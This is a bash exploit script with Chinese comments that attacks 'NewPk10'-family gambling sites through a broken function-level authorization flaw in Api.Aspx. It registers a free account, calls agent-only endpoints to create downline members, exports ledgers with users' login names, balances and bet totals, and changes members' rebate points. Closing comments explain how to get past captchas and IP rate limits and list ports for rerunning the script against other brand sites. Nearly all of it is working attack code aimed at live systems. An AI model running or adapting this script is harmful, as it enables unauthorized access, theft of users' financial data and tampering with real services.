# NewPk10 系博彩站 Api.Aspx：功能级越权（broken function level authorization）
# 零充值免费 Category=1 会员 → 直接调用 agent 专属接口：读返点区间 / 开下线会员 / 导出台账 / 调点
# 前置：目标暴露 https://<HOST>/NewPk10/Api.Aspx（ac= action 路由）；会话 = query 参数 Cid + 与开号完全一致的 User-Agent
set -u
HOST="${1:-https://<HOST>:<PORT>}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"
API="$HOST/NewPk10/Api.Aspx"
REF="$HOST/NewPk10/"
SLP=3.2
CURL="curl -k -s"

jget() { sed -n "s/.*\"$1\":\"\{0,1\}\([^\",}]*\).*/\1/p"; }
rnd()  { echo "Mx$(tr -dc 0-9 </dev/urandom | head -c 7)"; }

echo "=== [0] 指纹 ==="
$CURL -A "$UA" -H "Referer: $REF" -o /dev/null -w 'HTTP %{http_code} len %{size_download}\n' "$API?ac=GetWebConfig"; sleep $SLP

echo "=== [1] 匿名开号（无验证码分支），拿 Cid ==="
U=$(rnd)
RESP=$($CURL -A "$UA" -H "Referer: $REF" "$API?ac=UserRegister&UserName=$U&UserPass=Test123456&ConfirmPass=Test123456")
echo "$RESP"
CID=$(echo "$RESP" | jget Cid); UID_=$(echo "$RESP" | jget UserId)
if [ -z "$CID" ]; then
  echo "[!] UserRegister 未签 Cid（可能 Status:5 人机验证）→ 退试玩分支"
  R2=$($CURL -A "$UA" -H "Referer: $REF" "$API?ac=UserRegisterTest&pass=Test123456")
  echo "$R2"; CID=$(echo "$R2" | jget Cid); UID_=$(echo "$R2" | jget UserId)
fi
[ -z "$CID" ] && { echo "[!] 开号失败：看 Status:1 节流 / Status:5 人机验证"; exit 1; }
echo "Cid=$CID UserId=$UID_"; sleep $SLP

echo "=== [2] 权限探针：免费号是否被当作代理 ==="
AG=$($CURL -A "$UA" -H "Referer: $REF" "$API?ac=GetAgentSet&Cid=$CID")
echo "$AG"
MIN=$(${SHELL:-/bin/sh} -c "echo '$AG' | $(declare -f jget); jget MinPoints")
MAX=$(${SHELL:-/bin/sh} -c "echo '$AG' | $(declare -f jget); jget MaxPoints")
MIN=${MIN:-1900}; MAX=${MAX:-1980}
echo "返点区间 $MIN ~ $MAX（超出区间 AddTeamMember 会回 Status:2「返点设置异常」）"

echo "=== [3] 开下线会员（Category 由客户端指定）==="
U1=$(rnd)
$CURL -A "$UA" -H "Referer: $REF" "$API?ac=AddTeamMember&UserName=$U1&Points=$(( (MIN+MAX)/2 ))&Category=1&Cid=$CID"; echo; sleep $SLP
U2=$(rnd)
$CURL -A "$UA" -H "Referer: $REF" "$API?ac=AddTeamMember&UserName=$U2&Points=$MIN&Category=4&Cid=$CID"; echo; sleep $SLP

echo "=== [4] 代理级台账（会员号/登录名/余额/投注额/类别）==="
$CURL -A "$UA" -H "Referer: $REF" "$API?ac=GetTeamUser&Page=1&Cid=$CID"; echo; sleep $SLP
$CURL -A "$UA" -H "Referer: $REF" "$API?ac=GetTeamSearch&Keys=$U1&Cid=$CID"; echo; sleep $SLP

echo "=== [5] 对下线调点 ==="
NEWID=$(echo "$($CURL -A "$UA" -H "Referer: $REF" "$API?ac=GetTeamSearch&Keys=$U1&Cid=$CID")" | jget MemberId)
echo "目标 MemberId=$NEWID"
$CURL -A "$UA" -H "Referer: $REF" "$API?ac=SetUserPoints&MemberId=$NEWID&Points=$MAX&Cid=$CID"; echo

# <REDACTED>====== 判据 <REDACTED>======
# 功能级越权成立三件套：
#   a. 免费号（Balance 0.00，未充值）的 GetAgentSet 返回 "AddAgent":true（附 MinPoints/MaxPoints）
#   b. AddTeamMember 返回 Status:0 + UserId=<新号>，且 GetTeamSearch 能检索到该下线
#   c. GetTeamUser/GetTeamSearch 返回 MemberId/LoginName/Points/Balance/BetTotle —— 代理级视图
# 证伪：
#   - GetAgentSet → AddAgent:false                     ⇒ 该实例未开放代理面，停
#   - AddTeamMember → Status≠0「非代理不可开户」/「需充值」 ⇒ 该实例有资质校验，停
# 常见失败原因：
#   - Status:5「请先完成人机验证!」→ 该实例 UserRegister 挂了易盾，改 UserRegisterTest 或换端口
#   - Status:1「您的操作过于频繁」  → 单 IP 节流，间隔 ≥3s / 换出口 IP
#   - Status:2「返点设置异常，返点必须介于 a 至 b 之间」→ Points 不在 GetAgentSet 返回区间内（先读 MinPoints/MaxPoints）
#   - GetTeamUser → Status:3「还未推荐任何会员」/ SetUserPoints → Status:1「未找到对应会员数据」
#     ⇒ 不是鉴权拒绝，而是缺参数；该族身份模型 = 「当前登录会员即代理」
#   - GetUserInfo 恒 UserId:0 → Cid 过期 / Cid 放进了 Cookie / UA 与开号时不一致
#
# <REDACTED>= 同模板族：多端口复用 <REDACTED>=
# 同 IP 常见端口 :8017 :8018 :8019 :8123 :8125 :8126 :8161 :8166 :8175，逐个把 HOST 换掉重跑
# 即得「同一套 NewPk10 模板、多个品牌站」横向结论；不同品牌档位策略不同（有的 AddTeamMember 只对代理端放开），属正常。